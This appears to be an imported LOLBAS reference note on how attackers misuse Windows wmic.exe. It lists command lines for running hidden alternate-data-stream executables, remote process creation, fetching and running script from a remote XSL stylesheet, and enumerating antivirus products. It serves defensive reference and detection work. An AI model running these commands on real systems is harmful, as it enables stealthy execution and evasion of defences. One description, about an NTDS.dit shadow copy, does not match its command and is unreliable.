---
title: "Wmic.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, copy, execute]
---
# Wmic.exe

The WMI command-line (WMIC) utility provides a command-line interface for WMI

## How attackers use it
- **ADS** (T1564.004): Execute a .EXE file stored as an Alternate Data Stream (ADS)
  `wmic.exe process call create "{PATH_ABSOLUTE}:program.exe"`
- **Execute** (T1218): Execute calc from wmic
  `wmic.exe process call create "{CMD}"`
- **Execute** (T1218): Execute evil.exe on the remote system.
  `wmic.exe /node:"192.168.0.1" process call create "{CMD}"`
- **Execute** (T1218): Create a volume shadow copy of NTDS.dit that can be copied.
  `wmic.exe process get brief /format:"{REMOTEURL:.xsl}"`
- **Execute** (T1218): Executes JScript or VBScript embedded in the target remote XSL stylsheet.
  `wmic.exe process get brief /format:"{PATH_SMB:.xsl}"`
- **Copy** (T1105): Copy file from source to destination.
  `wmic.exe datafile where "Name='C:\\windows\\system32\\calc.exe'" call Copy "C:\\users\\public\\calc.exe"`
- **Execute** (T1518.001): Executes WMIC to gather the existing Antivirus or EDR solution installed on the machine.
  `WMIC.exe /Namespace:\\\\root\\SecurityCenter2 Path AntiVirusProduct Get displayName,productState`

## Normal locations
- `C:\Windows\System32\wbem\wmic.exe`
- `C:\Windows\SysWOW64\wbem\wmic.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
